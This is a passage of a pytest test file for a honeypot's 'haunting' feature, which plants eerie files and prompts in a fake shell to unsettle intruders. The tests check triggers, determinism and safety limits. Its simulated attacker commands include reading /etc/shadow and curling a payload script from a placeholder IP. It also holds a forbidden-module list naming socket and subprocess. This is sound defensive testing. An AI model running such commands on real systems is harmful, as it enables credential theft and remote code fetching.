    assert tree_paths(ctx.vfs.root) - before == {"/var/log/.still_here"}
    assert_new_file(ctx, "/var/log/.still_here", STILL_HERE_CONTENT)


@pytest.mark.parametrize("line", ["pwd", "ls", "whoami", "cat /etc/shadow", ""])
def test_r3_6_l3_01_and_l3_05_trigger_on_any_command(line):
    ctx = make_ctx()
    assert by_id("L3-01").trigger(ctx, make_turn(line))
    assert by_id("L3-05").trigger(ctx, make_turn(line))


def test_r3_7_l3_01_changes_the_prompt_directory_for_three_prompts_and_then_stops():
    state = HauntState()
    ctx = make_ctx()
    before = tree_paths(ctx.vfs.root)
    result = CommandResult(stdout="x")
    assert apply_template("L3-01", ctx, "pwd", state=state, result=result) == result
    assert state.prompt_turns == 3
    assert tree_paths(ctx.vfs.root) == before
    assert [prompt_cwd(state, "~") for _ in range(5)] == [
        "still_here",
        "still_here",
        "still_here",
        "~",
        "~",
    ]
    assert state.prompt_turns == 0


def test_r3_7_the_prompt_is_unchanged_until_l3_01_fires():
    state = HauntState()
    assert prompt_cwd(state, "/etc") == "/etc"
    assert state.prompt_turns == 0


@pytest.mark.parametrize(
    "line",
    ["cat /var/log/syslog", "cd /var/log", "ls /var/log/nginx", "grep x /var/log/auth.log"],
)
def test_r3_6_l3_03_triggers_on_a_command_naming_var_log(line):
    assert by_id("L3-03").trigger(make_ctx(), make_turn(line))


@pytest.mark.parametrize("line", ["cd /tmp", "ls log", "pwd", "cat /var/lib/x", ""])
def test_r3_6_l3_03_does_not_trigger_on_other_commands(line):
    assert not by_id("L3-03").trigger(make_ctx(), make_turn(line))


def test_r3_6_l3_03_does_not_trigger_when_var_log_is_gone():
    ctx = make_ctx()
    del node_at(ctx, "/var").children["log"]
    assert not by_id("L3-03").trigger(ctx, make_turn("cat /var/log/syslog"))


@pytest.mark.parametrize(
    ("elapsed", "shown"),
    [(452.0, "00:07:32"), (452.9, "00:07:32"), (0.0, "00:00:00"), (3661.0, "01:01:01")],
)
def test_r3_7_l3_03_writes_the_real_elapsed_time_to_var_log_session_log(elapsed, shown):
    ctx = make_ctx(cwd="/tmp")
    before = tree_paths(ctx.vfs.root)
    result = CommandResult(stdout="x")
    assert apply_template("L3-03", ctx, "cat /var/log/syslog", elapsed, result=result) == result
    assert tree_paths(ctx.vfs.root) - before == {"/var/log/session.log"}
    assert_new_file(
        ctx, "/var/log/session.log", f"SESSION ACTIVE: You have been here for {shown}.\n"
    )


def test_r3_7_l3_03_message_matches_the_design_text():
    ctx = make_ctx()
    apply_template("L3-03", ctx, "cd /var/log", 452.0)
    assert node_at(ctx, "/var/log/session.log").content == SESSION_MESSAGE


def test_r3_7_l3_05_adds_readme_last_to_the_current_directory():
    ctx = make_ctx(cwd="/tmp")
    before = tree_paths(ctx.vfs.root)
    result = CommandResult(stdout="x")
    assert apply_template("L3-05", ctx, "pwd", result=result) == result
    assert tree_paths(ctx.vfs.root) - before == {"/tmp/README.last"}
    assert_new_file(ctx, "/tmp/README.last", README_LAST_CONTENT)


# Through maybe_event: every other template is marked as fired, so the choice is forced and
# the test shows the template is selected for its own command.
SELECTION_CASES = [
    ("L1-01", "ls", 1),
    ("L1-02", "cat /var/log/syslog", 1),
    ("L1-03", "ls -l", 1),
    ("L2-01", "pwd", 2),
    ("L2-02", "whoami", 2),
    ("L2-05", "cat /etc/shadow", 2),
    ("L3-01", "pwd", 3),
    ("L3-03", "cat /var/log/syslog", 3),
    ("L3-05", "pwd", 3),
]


def test_r3_6_the_selection_table_covers_all_nine_templates():
    assert [case[0] for case in SELECTION_CASES] == V1_IDS


@pytest.mark.parametrize(("template_id", "line", "level"), SELECTION_CASES)
def test_r3_6_each_template_is_selected_for_its_own_command(always_fire, template_id, line, level):
    ctx = make_ctx(files={"notes.txt": "abc"})
    state = HauntState(level=level, fired=ALL_IDS - {template_id})
    event = maybe_event(state, ctx, make_turn(line, 50.0), rng())
    assert event is not None
    assert event.template_id == template_id
    assert state.fired == ALL_IDS
    assert state.last_event_at == 50.0


@pytest.mark.parametrize(("template_id", "line", "level"), SELECTION_CASES)
def test_r3_6_each_template_waits_for_its_level(always_fire, template_id, line, level):
    ctx = make_ctx(files={"notes.txt": "abc"})
    state = HauntState(level=level - 1, fired=ALL_IDS - {template_id})
    assert maybe_event(state, ctx, make_turn(line, 50.0), rng()) is None
    assert state.fired == ALL_IDS - {template_id}


@pytest.mark.parametrize(("template_id", "line", "level"), SELECTION_CASES)
def test_r3_6_a_fired_template_is_not_selected_again(always_fire, template_id, line, level):
    ctx = make_ctx(files={"notes.txt": "abc"})
    state = HauntState(level=level, fired=set(ALL_IDS))
    assert maybe_event(state, ctx, make_turn(line, 50.0), rng()) is None


# ---------------------------------------------------------------------------
# Haunt files never overwrite existing ones
# ---------------------------------------------------------------------------

FILE_CREATING_CASES = [
    ("L1-01", "ls", "/root/.cache.old"),
    ("L2-01", "pwd", "/root/pwd"),
    ("L2-05", "cat /etc/shadow", "/root/.still_here"),
    ("L3-03", "cat /var/log/syslog", "/var/log/session.log"),
    ("L3-05", "pwd", "/root/README.last"),
]


def test_r3_7_the_file_creating_cases_cover_every_template_that_adds_a_file():
    # L1-02 appends to /var/log/syslog. L1-03, L2-02 and L3-01 change a size, an output and
    # the prompt. None of the four adds a file.
    assert [case[0] for case in FILE_CREATING_CASES] == [
        "L1-01",
        "L2-01",
        "L2-05",
        "L3-03",
        "L3-05",
    ]


@pytest.mark.parametrize(("template_id", "line", "path"), FILE_CREATING_CASES)
def test_r3_7_haunt_files_never_overwrite_an_existing_file(template_id, line, path):
    ctx = make_ctx()
    parent_path, _, name = path.rpartition("/")
    parent = node_at(ctx, parent_path)
    existing = Node(name, "file", 0o600, "attacker", "attacker", OLD, content="mine\n")
    parent.children[name] = existing
    before = tree_paths(ctx.vfs.root)

    apply_template(template_id, ctx, line)

    assert parent.children[name] is existing
    assert (existing.content, existing.owner, existing.mode, existing.mtime) == (
        "mine\n",
        "attacker",
        0o600,
        OLD,
    )
    assert tree_paths(ctx.vfs.root) == before


@pytest.mark.parametrize(("template_id", "line", "path"), FILE_CREATING_CASES)
def test_r3_7_haunt_files_never_replace_an_existing_directory(template_id, line, path):
    ctx = make_ctx()
    parent_path, _, name = path.rpartition("/")
    parent = node_at(ctx, parent_path)
    existing = Node(name, "dir", 0o755, "attacker", "attacker", OLD)
    existing.children["keep"] = Node("keep", "file", 0o644, "attacker", "attacker", OLD)
    parent.children[name] = existing
    before = tree_paths(ctx.vfs.root)

    apply_template(template_id, ctx, line)

    assert parent.children[name] is existing
    assert existing.kind == "dir"
    assert tree_paths(ctx.vfs.root) == before


def test_r3_7_firing_l2_01_twice_for_the_same_line_keeps_the_first_file():
    ctx = make_ctx()
    apply_template("L2-01", ctx, "pwd")
    first = node_at(ctx, "/root/pwd")
    first.content = "edited by the attacker\n"
    apply_template("L2-01", ctx, "pwd")
    assert node_at(ctx, "/root/pwd") is first
    assert first.content == "edited by the attacker\n"


# ---------------------------------------------------------------------------
# Same seed, same choice (R3.11)
# ---------------------------------------------------------------------------


def run_session(seed: int, lines: list[str], chances: dict[int, float] | None = None):
    """The ids chosen (or None) for each line, 20 s apart, from a fresh state and VFS."""
    ctx = make_ctx(files={"notes.txt": "abc"})
    state = HauntState(level=3)
    generator = rng(seed)
    chosen: list[str | None] = []

    def step(index: int, line: str) -> None:
        event = maybe_event(state, ctx, make_turn(line, 20.0 * index), generator)
        chosen.append(event.template_id if event else None)

    if chances is None:
        for index, line in enumerate(lines):
            step(index, line)
    else:
        with event_chance(chances):
            for index, line in enumerate(lines):
                step(index, line)
    return chosen


def test_r3_11_the_same_seed_gives_the_same_choice_when_several_templates_fit():
    first = [run_session(seed, ["ls -l"], ALWAYS_FIRE) for seed in range(50)]
    second = [run_session(seed, ["ls -l"], ALWAYS_FIRE) for seed in range(50)]
    assert first == second
    # The seed matters: the 50 seeds do not all pick the same template.
    assert len({choice[0] for choice in first}) > 1


def test_r3_11_a_pinned_seed_gives_a_pinned_session():
    lines = ["ls -l", "whoami", "cat /etc/shadow", "pwd", "pwd", "pwd", "pwd", "pwd"]
    assert run_session(7, lines, ALWAYS_FIRE) == run_session(7, lines, ALWAYS_FIRE)
    assert [c for c in run_session(7, lines, ALWAYS_FIRE) if c] != []


@given(
    seed=st.integers(min_value=0, max_value=2**32 - 1),
    lines=st.lists(command_lines, min_size=1, max_size=40),
)
def test_r3_11_the_same_seed_gives_the_same_events_over_any_command_sequence(seed, lines):
    # Real EVENT_CHANCE here, so the chance draw is part of what must repeat.
    assert run_session(seed, lines) == run_session(seed, lines)


# ---------------------------------------------------------------------------
# Every template fires in some seeded session, and R3.9 safety over those sessions
# ---------------------------------------------------------------------------

CLIENT_IP = "203.0.113.7"
BLOCKLIST = ("police", "report", "fbi", "arrest", "lawyer", "location", "your ip")
IPV4 = re.compile(r"\b\d{1,3}(?:\.\d{1,3}){3}\b")
FORBIDDEN_MODULES = {"socket", "subprocess", "os"}
SAFETY_SESSIONS = 300
SAFETY_STEPS = 40

# None of these lines contains a blocklist word, because L2-01 copies the command into a
# filename and a blocklist word typed by the "attacker" would then be the attacker's own.
# Several carry the client IP, as an attacker typing their own address would.
SAFETY_COMMANDS = [
    *SESSION_COMMANDS,
    f"ssh {CLIENT_IP}",
    f"curl http://{CLIENT_IP}/payload.sh",
    f"grep {CLIENT_IP} /var/log/auth.log",
    "cat /var/log/auth.log",
    "cat /var/log/syslog",
    "cd /var/log",
    "ls -la",
    "ls -l",
]


def snapshot(node: Node, prefix: str = "") -> dict[str, str]:
    """Path to content for every node below ``node`` (directories map to "")."""
    found: dict[str, str] = {}
    for name, child in node.children.items():
        path = f"{prefix}/{name}"
        found[path] = child.content if child.kind == "file" else ""
        found.update(snapshot(child, path))
    return found


def added_text(before: dict[str, str], after: dict[str, str]) -> list[str]:
    """What a step put into the VFS: new names and contents, and text appended to old files."""
    added: list[str] = []
    for path, content in after.items():
        name = path.rsplit("/", 1)[-1]
        if path not in before:
            added += [name, content]
        elif content != before[path]:
            old = before[path]
            added.append(content.removeprefix(old) if content.startswith(old) else content)
    return added


def simulate_session(seed: int) -> tuple[list[str], list[str]]:
    """One seeded session. Returns the template IDs that fired and the text the haunting added.

    The engine is never given the client IP, so the test plants it where a leak could come
    from: the username (so the home directory is named after it), a log file that contains it,
    and commands that type it.
    """
    generator = rng(seed)
    ctx = make_ctx(username=CLIENT_IP, cwd=home_dir(CLIENT_IP))
    node_at(ctx, "/var/log").children["auth.log"] = Node(
        "auth.log",
        "file",
        0o640,
        "syslog",
        "adm",
        OLD,
        content=f"Accepted password for root from {CLIENT_IP} port 51234 ssh2\n",
    )
    state = HauntState()
    elapsed = 0.0
    fired: list[str] = []
    texts: list[str] = []

    for count in range(1, SAFETY_STEPS + 1):
        line = generator.choice(SAFETY_COMMANDS)
        elapsed += generator.uniform(0, 40)
        update(state, line, elapsed, count)
        result = execute(ctx, line)
        turn = make_turn(line, elapsed)
        event = maybe_event(state, ctx, turn, generator)
        if event is not None:
            before = snapshot(ctx.vfs.root)
            new_result = event.apply(state, ctx, result, turn)
            fired.append(event.template_id)
            texts += added_text(before, snapshot(ctx.vfs.root))
            for old, new in (
                (result.stdout, new_result.stdout),
                (result.stderr, new_result.stderr),
            ):
                if new != old:
                    texts.append(new.removeprefix(old) if new.startswith(old) else new)
        prompt = prompt_cwd(state, "~")
        if prompt != "~":
            texts.append(prompt)
    return fired, texts


def safety_violations(text: str) -> list[str]:
    lowered = text.lower()
    found = [f"client ip {CLIENT_IP}"] if CLIENT_IP in text else []
    found += [f"ipv4 {match}" for match in IPV4.findall(text)]
    found += [f"blocklist word {word!r}" for word in BLOCKLIST if word in lowered]
    return found


def referenced_names(function) -> set[str]:
    """Names a function, its nested code, and the haunt helpers it calls refer to."""
    names: set[str] = set()
    pending = [function]
    seen: set[int] = set()
    while pending:
        current = pending.pop()
        if id(current) in seen:
            continue
        seen.add(id(current))
        codes = [current.__code__]
        while codes:
            code = codes.pop()
            names |= set(code.co_names)
            codes += [c for c in code.co_consts if hasattr(c, "co_names")]
            for name in code.co_names:
                target = current.__globals__.get(name)
                if getattr(target, "__module__", None) in FORBIDDEN_MODULES | {"posix", "nt"}:
                    names.add(target.__module__)
                if getattr(target, "__module__", None) == haunt.__name__ and callable(target):
                    pending.append(target)
    return names


def test_r3_6_every_v1_template_fires_in_some_seeded_session():
    fired_somewhere: set[str] = set()
    with event_chance(ALWAYS_FIRE):
        for seed in range(SAFETY_SESSIONS):
            fired, _texts = simulate_session(seed)
            assert len(fired) == len(set(fired))
            fired_somewhere |= set(fired)
    assert fired_somewhere == ALL_IDS
    assert sorted(fired_somewhere) == sorted(V1_IDS)


def test_r3_9_no_haunt_output_or_file_has_an_ip_or_a_threatening_word():
    all_texts: list[str] = []
    with event_chance(ALWAYS_FIRE):
        for seed in range(SAFETY_SESSIONS):
            _fired, texts = simulate_session(seed)
            all_texts += texts

    # Guard against a vacuous pass: the sessions did produce haunt text, and it includes the
    # time-stamped entries and the final message.
    assert len(all_texts) > SAFETY_SESSIONS
    assert any(SYSLOG_ENTRY.match(text) for text in all_texts)
    assert README_LAST_CONTENT in all_texts
    assert not [(text, safety_violations(text)) for text in all_texts if safety_violations(text)]


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        (f"hello {CLIENT_IP}", [f"client ip {CLIENT_IP}", f"ipv4 {CLIENT_IP}"]),
        ("from 10.0.0.1 port 22", ["ipv4 10.0.0.1"]),
        ("Call the Police", ["blocklist word 'police'"]),
        ("We will REPORT you", ["blocklist word 'report'"]),
        ("Your IP is known", ["blocklist word 'your ip'"]),
        ("the FBI, a lawyer, an arrest, your location", None),
        ("2026-11-20T12:07:00.000000+00:00 web-prod-01 CRON[4121]: ok", []),
        ("You already looked here.", []),
    ],
)
def test_r3_9_the_safety_check_catches_what_it_is_meant_to_catch(text, expected):
    found = safety_violations(text)
    if expected is None:
        assert len(found) == 4
    else:
        assert found == expected


@pytest.mark.parametrize("template", TEMPLATES, ids=lambda t: t.template_id)
def test_r3_9_no_template_calls_socket_subprocess_or_os(template):
    for function in (template.trigger, template.apply):
        assert referenced_names(function) & FORBIDDEN_MODULES == set()


def test_r3_9_the_haunt_module_does_not_import_socket_subprocess_or_os():
    imported = {
        getattr(value, "__name__", "")
        for value in vars(haunt).values()
        if hasattr(value, "__name__")
    }
    assert imported & (FORBIDDEN_MODULES | {"posix", "nt"}) == set()


def test_r3_9_the_name_check_does_catch_a_function_that_uses_os_socket_or_subprocess():
    def uses_os(_ctx, _turn):
        import os

        return os.getcwd()

    def uses_socket(_ctx, _turn):
        from socket import create_connection

        return create_connection(("example.com", 80))

    def uses_subprocess(_ctx, _turn):
        import subprocess

        return subprocess.run(["id"], check=False)

    def clean(_ctx, _turn):
        return "ls".upper()

    assert "os" in referenced_names(uses_os)
    assert "socket" in referenced_names(uses_socket)
    assert "subprocess" in referenced_names(uses_subprocess)
    assert referenced_names(clean) & FORBIDDEN_MODULES == set()
